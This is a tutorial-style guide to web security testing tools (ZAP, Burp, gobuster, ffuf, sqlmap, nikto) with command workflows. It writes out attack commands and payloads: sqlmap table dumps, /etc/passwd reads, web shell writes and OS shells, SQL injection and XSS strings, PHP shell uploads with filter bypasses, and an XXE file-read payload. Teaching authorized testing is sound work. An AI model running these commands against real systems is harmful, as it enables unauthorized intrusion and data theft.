# Web Security Testing Tools Guide

Web application security testing is crucial for identifying vulnerabilities in web applications. This guide covers tools for web vulnerability scanning, enumeration, and exploitation.

## Table of Contents
1. [Tools Overview](#tools-overview)
2. [OWASP ZAP](#owasp-zap)
3. [Burp Suite Community](#burp-suite-community)
4. [Directory and File Enumeration](#directory-and-file-enumeration)
5. [SQL Injection Tools](#sql-injection-tools)
6. [Web Scanners](#web-scanners)
7. [Common Workflows](#common-workflows)

## Tools Overview

| Tool | Purpose | Type | Difficulty |
|------|---------|------|------------|
| OWASP ZAP | Web app scanner & proxy | Suite | Medium |
| Burp Suite | Web testing suite | Suite | Medium |
| sqlmap | SQL injection automation | Scanner | Easy |
| gobuster | Directory/file brute forcing | Enumeration | Easy |
| ffuf | Web fuzzer | Enumeration | Easy |
| nikto | Web server scanner | Scanner | Easy |
| curl/wget | HTTP clients | Utility | Easy |
| wfuzz | Web fuzzer | Fuzzer | Medium |

## OWASP ZAP

### Overview
OWASP ZAP (Zed Attack Proxy) is a free, open-source web application security scanner. It's designed for both beginners and professionals.

### Launch ZAP

```bash
zap
# or
cd tools/web-security/zap && ./zap.sh
```

### Quick Start

#### 1. Automated Scan

```
1. Launch ZAP
2. Click "Automated Scan"
3. Enter target URL: http://example.com
4. Click "Attack"
5. Wait for scan to complete
6. Review alerts in the Alerts tab
```

#### 2. Manual Exploration

```
1. Launch ZAP
2. Set up browser proxy (localhost:8080)
3. Browse target application
4. ZAP will capture all requests
5. Right-click site → Active Scan
6. Review results
```

### Browser Proxy Configuration

**Firefox:**
```
Preferences → Network Settings → Manual Proxy Configuration
HTTP Proxy: 127.0.0.1
Port: 8080
Use this proxy for HTTPS: checked
```

**Chrome (use FoxyProxy extension):**
```
Install FoxyProxy
Add proxy: 127.0.0.1:8080
```

### Key Features

#### Spider/Crawler
Automatically discovers pages:
```
Right-click target → Attack → Spider
```

#### Active Scanner
Tests for vulnerabilities:
```
Right-click target → Attack → Active Scan
```

#### Fuzzer
Test parameters with custom payloads:
```
Right-click request → Attack → Fuzz
Select parameter
Add payloads
Start fuzzer
```

#### Manual Request Editor
```
Right-click request → Open/Resend with Request Editor
Modify request
Send
```

### API Scanning

```bash
# Import OpenAPI/Swagger definition
File → Import → Import an OpenAPI definition

# Or use ZAP API
zap-cli quick-scan -s xss,sqli http://api.example.com
```

### Command Line

```bash
# Start ZAP in daemon mode
zap.sh -daemon -port 8080

# Quick scan
zap-cli quick-scan http://example.com

# Full scan
zap-cli active-scan http://example.com

# Generate report
zap-cli report -o report.html -f html
```

### Example: Scanning a Web App

```bash
# 1. Start ZAP in headless mode
zap.sh -daemon -config api.disablekey=true -port 8080 &

# 2. Wait for ZAP to start
sleep 30

# 3. Spider the site
curl "http://localhost:8080/JSON/spider/action/scan/?url=http://testphp.vulnweb.com&context="

# 4. Wait for spider to complete
while [ "$(curl -s 'http://localhost:8080/JSON/spider/view/status')" != '{"status":"100"}' ]; do
    sleep 5
done

# 5. Active scan
curl "http://localhost:8080/JSON/ascan/action/scan/?url=http://testphp.vulnweb.com&context="

# 6. Wait for scan to complete
while [ "$(curl -s 'http://localhost:8080/JSON/ascan/view/status')" != '{"status":"100"}' ]; do
    sleep 10
done

# 7. Get results
curl "http://localhost:8080/OTHER/core/other/htmlreport/" > report.html

# 8. Stop ZAP
killall java
```

## Burp Suite Community

### Overview
Burp Suite is the most popular web application security testing tool. The Community Edition is free but with limited features.

### Installation

Burp Suite Community requires manual download:
```
1. Visit https://portswigger.net/burp/communitydownload
2. Download Linux version
3. Run the installer
```

### Quick Start

```bash
# Launch Burp (after installation)
burpsuite
```

#### Setup Proxy

```
1. Proxy tab → Options
2. Proxy Listeners should show 127.0.0.1:8080
3. Configure browser (same as ZAP above)
4. Visit http://burp in browser
5. Download and install CA certificate
```

### Key Features

#### Proxy
- Intercept and modify HTTP/HTTPS requests
- Forward, drop, or edit requests in real-time

#### Repeater
- Manually modify and resend requests
- Test individual parameters

#### Intruder
- Automated custom attacks
- Brute forcing, fuzzing

**Example positions:**
```
POST /login HTTP/1.1
Host: example.com

username=§admin§&password=§password§
```

#### Scanner (Pro only)
- Automated vulnerability scanning
- Not available in Community Edition

### Example: Testing Authentication

```
1. Start Burp, configure proxy
2. Browse to login page
3. Intercept login request
4. Send to Repeater (Ctrl+R)
5. Modify username/password
6. Test for:
   - SQL injection: ' OR '1'='1
   - Username enumeration
   - Weak passwords
7. Send to Intruder for brute force
```

## Directory and File Enumeration

### gobuster

Fast directory/file/DNS brute forcing tool.

```bash
# Directory enumeration
gobuster dir -u http://example.com -w /usr/share/wordlists/dirb/common.txt

# With specific extensions
gobuster dir -u http://example.com -w wordlist.txt -x php,html,txt

# With cookies
gobuster dir -u http://example.com -w wordlist.txt -c "session=abc123"

# Follow redirects
gobuster dir -u http://example.com -w wordlist.txt -r

# Ignore SSL errors
gobuster dir -u https://example.com -w wordlist.txt -k

# Custom User-Agent
gobuster dir -u http://example.com -w wordlist.txt -a "Mozilla/5.0"

# Show response length
gobuster dir -u http://example.com -w wordlist.txt -l

# Threads (default 10)
gobuster dir -u http://example.com -w wordlist.txt -t 50

# DNS subdomain enumeration
gobuster dns -d example.com -w subdomains.txt

# VHost enumeration
gobuster vhost -u http://example.com -w subdomains.txt
```

### ffuf

Fast web fuzzer written in Go.

```bash
# Directory fuzzing
ffuf -u http://example.com/FUZZ -w wordlist.txt

# File fuzzing with extensions
ffuf -u http://example.com/FUZZ -w wordlist.txt -e .php,.html,.txt

# Parameter fuzzing (GET)
ffuf -u http://example.com/page?param=FUZZ -w wordlist.txt

# POST data fuzzing
ffuf -u http://example.com/login -X POST -d "username=admin&password=FUZZ" -w passwords.txt

# Header fuzzing
ffuf -u http://example.com -H "X-Header: FUZZ" -w wordlist.txt

# Subdomain fuzzing
ffuf -u http://FUZZ.example.com -w subdomains.txt

# VHost fuzzing
ffuf -u http://example.com -H "Host: FUZZ.example.com" -w subdomains.txt

# Filter by HTTP status
ffuf -u http://example.com/FUZZ -w wordlist.txt -fc 404

# Filter by response size
ffuf -u http://example.com/FUZZ -w wordlist.txt -fs 4242

# Match HTTP status
ffuf -u http://example.com/FUZZ -w wordlist.txt -mc 200,301,302

# Save output
ffuf -u http://example.com/FUZZ -w wordlist.txt -o results.json -of json

# Recursive fuzzing
ffuf -u http://example.com/FUZZ -w wordlist.txt -recursion -recursion-depth 2

# Multiple wordlists
ffuf -u http://example.com/W1/W2 -w wordlist1.txt:W1 -w wordlist2.txt:W2
```

### dirb

Simple directory brute forcer.

```bash
# Basic scan
dirb http://example.com

# With custom wordlist
dirb http://example.com /usr/share/wordlists/dirb/big.txt

# Save output
dirb http://example.com -o results.txt

# Scan with extensions
dirb http://example.com -X .php,.html

# With authentication
dirb http://example.com -u username:password
```

### Common Wordlists

```bash
# Included with Kali/security distros
/usr/share/wordlists/dirb/common.txt
/usr/share/wordlists/dirb/big.txt
/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt

# SecLists (install separately)
git clone https://github.com/danielmiessler/SecLists.git ~/SecLists

# Common locations:
~/SecLists/Discovery/Web-Content/common.txt
~/SecLists/Discovery/Web-Content/raft-large-directories.txt
~/SecLists/Discovery/Web-Content/big.txt
```

## SQL Injection Tools

### sqlmap

Automated SQL injection and database takeover tool.

```bash
# Test URL
sqlmap -u "http://example.com/page?id=1"

# Test with POST data
sqlmap -u "http://example.com/login" --data="username=admin&password=pass"

# Test from Burp request
# 1. Save request to file: request.txt
# 2. Run:
sqlmap -r request.txt

# Specify parameter to test
sqlmap -u "http://example.com/page?id=1&name=test" -p id

# Database enumeration
sqlmap -u "http://example.com/page?id=1" --dbs

# Current database
sqlmap -u "http://example.com/page?id=1" --current-db

# Tables in database
sqlmap -u "http://example.com/page?id=1" -D database_name --tables

# Columns in table
sqlmap -u "http://example.com/page?id=1" -D database_name -T table_name --columns

# Dump table
sqlmap -u "http://example.com/page?id=1" -D database_name -T users --dump

# Dump all
sqlmap -u "http://example.com/page?id=1" --dump-all

# Read file (if permissions allow)
sqlmap -u "http://example.com/page?id=1" --file-read="/etc/passwd"

# Write file (dangerous!)
sqlmap -u "http://example.com/page?id=1" --file-write=shell.php --file-dest=/var/www/html/shell.php

# OS shell (if possible)
sqlmap -u "http://example.com/page?id=1" --os-shell

# Tamper scripts (evade WAF)
sqlmap -u "http://example.com/page?id=1" --tamper=space2comment

# Risk and level
sqlmap -u "http://example.com/page?id=1" --level=5 --risk=3

# Cookie-based
sqlmap -u "http://example.com/page" --cookie="id=1*"

# Batch mode (no user input)
sqlmap -u "http://example.com/page?id=1" --batch

# Random User-Agent
sqlmap -u "http://example.com/page?id=1" --random-agent
```

### Manual SQL Injection Testing

```bash
# Test for SQL injection
curl "http://example.com/page?id=1'"
curl "http://example.com/page?id=1 OR 1=1--"
curl "http://example.com/page?id=1 UNION SELECT NULL--"

# Time-based blind SQLi
curl "http://example.com/page?id=1 AND SLEEP(5)--"

# Boolean-based blind SQLi
curl "http://example.com/page?id=1 AND 1=1--"  # Should work
curl "http://example.com/page?id=1 AND 1=2--"  # Should fail
```

## Web Scanners

### nikto

Web server scanner that performs comprehensive tests.

```bash
# Basic scan
nikto -h http://example.com

# Scan with SSL
nikto -h https://example.com

# Scan specific port
nikto -h http://example.com -p 8080

# Save output
nikto -h http://example.com -o results.html -Format html

# Scan with specific plugins
nikto -h http://example.com -Plugins "headers,cookies"

# Custom User-Agent
nikto -h http://example.com -useragent "Mozilla/5.0"

# Scan multiple hosts
nikto -h hosts.txt

# Tune scan (see nikto -H for options)
nikto -h http://example.com -Tuning 123
```

### whatweb

Web technology identifier.

```bash
# Identify technologies
whatweb http://example.com

# Verbose output
whatweb -v http://example.com

# Aggressive mode
whatweb -a 3 http://example.com

# Scan multiple URLs
whatweb -i urls.txt

# Custom User-Agent
whatweb --user-agent="Mozilla/5.0" http://example.com

# Output to JSON
whatweb --log-json=results.json http://example.com
```

### curl - HTTP client

```bash
# Simple GET
curl http://example.com

# Save to file
curl http://example.com -o page.html

# Follow redirects
curl -L http://example.com

# Show headers
curl -I http://example.com

# Verbose output
curl -v http://example.com

# POST request
curl -X POST http://example.com/login -d "username=admin&password=pass"

# POST JSON
curl -X POST http://example.com/api -H "Content-Type: application/json" -d '{"key":"value"}'

# Custom headers
curl -H "X-Custom-Header: value" http://example.com

# Cookies
curl -b "session=abc123" http://example.com
curl -c cookies.txt http://example.com  # Save cookies

# Authentication
curl -u username:password http://example.com

# User-Agent
curl -A "Mozilla/5.0" http://example.com

# Upload file
curl -F "file=@/path/to/file" http://example.com/upload

# Time response
curl -w "@curl-format.txt" -o /dev/null -s http://example.com
# curl-format.txt contains timing variables
```

## Common Workflows

### Workflow 1: Initial Web Application Assessment

```bash
# 1. Technology fingerprinting
whatweb -a 3 http://target.com

# 2. Port scan for web services
nmap -p 80,443,8000-9000 target.com

# 3. Directory enumeration
gobuster dir -u http://target.com -w /usr/share/wordlists/dirb/common.txt -x php,html,txt

# 4. Nikto scan
nikto -h http://target.com -o nikto_report.html -Format html

# 5. Manual exploration with ZAP/Burp proxy

# 6. Automated scan with ZAP
zap-cli quick-scan -s xss,sqli http://target.com

# 7. Review results and test manually
```

### Workflow 2: API Testing

```bash
# 1. Discover API endpoints
ffuf -u http://api.target.com/FUZZ -w api-endpoints.txt

# 2. Test each endpoint
curl http://api.target.com/users
curl http://api.target.com/users/1

# 3. Test authentication
curl -H "Authorization: Bearer token" http://api.target.com/users

# 4. Fuzz parameters
ffuf -u "http://api.target.com/users?id=FUZZ" -w numbers.txt

# 5. Test with different methods
curl -X GET http://api.target.com/users/1
curl -X POST http://api.target.com/users -d '{"name":"test"}'
curl -X PUT http://api.target.com/users/1 -d '{"name":"updated"}'
curl -X DELETE http://api.target.com/users/1

# 6. Look for vulnerabilities:
# - IDOR (Insecure Direct Object References)
# - Broken authentication
# - Excessive data exposure
# - Missing rate limiting
```

### Workflow 3: SQL Injection Testing

```bash
# 1. Find potential injection points
# URLs with parameters, forms, cookies, headers

# 2. Manual testing
curl "http://target.com/page?id=1'"
# Look for SQL errors

# 3. Automated testing with sqlmap
sqlmap -u "http://target.com/page?id=1" --batch --random-agent

# 4. If found, enumerate
sqlmap -u "http://target.com/page?id=1" --dbs --batch

# 5. Dump specific data
sqlmap -u "http://target.com/page?id=1" -D dbname -T users --dump --batch

# 6. Document and report
```

### Workflow 4: Authenticated Testing

```bash
# 1. Capture authentication request with Burp/ZAP
# 2. Export request to file

# 3. Use with ffuf
ffuf -u http://target.com/FUZZ -w wordlist.txt -b "session=abc123"

# 4. Use with sqlmap
sqlmap -r request.txt --cookie="session=abc123"

# 5. Use with gobuster
gobuster dir -u http://target.com -w wordlist.txt -c "session=abc123"
```

## Common Vulnerabilities to Test

### 1. Cross-Site Scripting (XSS)

```bash
# Reflected XSS
curl "http://target.com/search?q=<script>alert('XSS')</script>"

# Stored XSS
curl -X POST http://target.com/comment -d "comment=<script>alert('XSS')</script>"

# DOM XSS
# Test in browser, check for unsafe JavaScript
```

### 2. CSRF (Cross-Site Request Forgery)

```bash
# Check if requests have CSRF tokens
# Try making request without token
# Try using token from different session
```

### 3. IDOR (Insecure Direct Object References)

```bash
# Access your resource
curl -b "session=abc" http://target.com/user/123

# Try accessing someone else's
curl -b "session=abc" http://target.com/user/124
```

### 4. File Upload Vulnerabilities

```bash
# Upload PHP shell
curl -F "file=@shell.php" http://target.com/upload

# Try bypasses:
# - shell.php.jpg
# - shell.jpg (with PHP code)
# - Change Content-Type
# - Null byte: shell.php%00.jpg
```

### 5. XXE (XML External Entity)

```xml
<!--?xml version="1.0" ?-->
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<foo>&xxe;</foo>
```

```bash
curl -X POST http://target.com/api -H "Content-Type: application/xml" -d @xxe.xml
```

## Best Practices

### 1. Always Get Authorization
- Never test applications you don't own or have permission to test
- Get written permission before starting

### 2. Minimize Impact
```bash
# Use threads wisely
gobuster dir -u http://target.com -w wordlist.txt -t 10

# Add delays
ffuf -u http://target.com/FUZZ -w wordlist.txt -p 0.1-0.5
```

### 3. Document Everything
```bash
# Take notes
echo "Found SQL injection in id parameter" >> findings.txt
echo "$(date): http://target.com/page?id=1'" >> findings.txt

# Save requests/responses
curl -v http://target.com 2>&1 | tee request.log
```

### 4. Use Safe Test Environments
- Test on staging environments when possible
- Use practice labs:
  - DVWA (Damn Vulnerable Web Application)
  - WebGoat
  - Juice Shop
  - HackTheBox

## Quick Reference

### OWASP Top 10 (2021)
1. Broken Access Control
2. Cryptographic Failures
3. Injection
4. Insecure Design
5. Security Misconfiguration
6. Vulnerable and Outdated Components
7. Identification and Authentication Failures
8. Software and Data Integrity Failures
9. Security Logging and Monitoring Failures
10. Server-Side Request Forgery (SSRF)

### Common HTTP Status Codes
- 200: OK
- 301: Moved Permanently
- 302: Found (redirect)
- 400: Bad Request
- 401: Unauthorized
- 403: Forbidden
- 404: Not Found
- 500: Internal Server Error
- 503: Service Unavailable

### Useful Headers
```
User-Agent: Custom user agent
Cookie: session=value
Authorization: Bearer token
X-Forwarded-For: 127.0.0.1
Content-Type: application/json
Referer: http://example.com
```

---

Next: [Debugging Guide](./04-debugging.md)
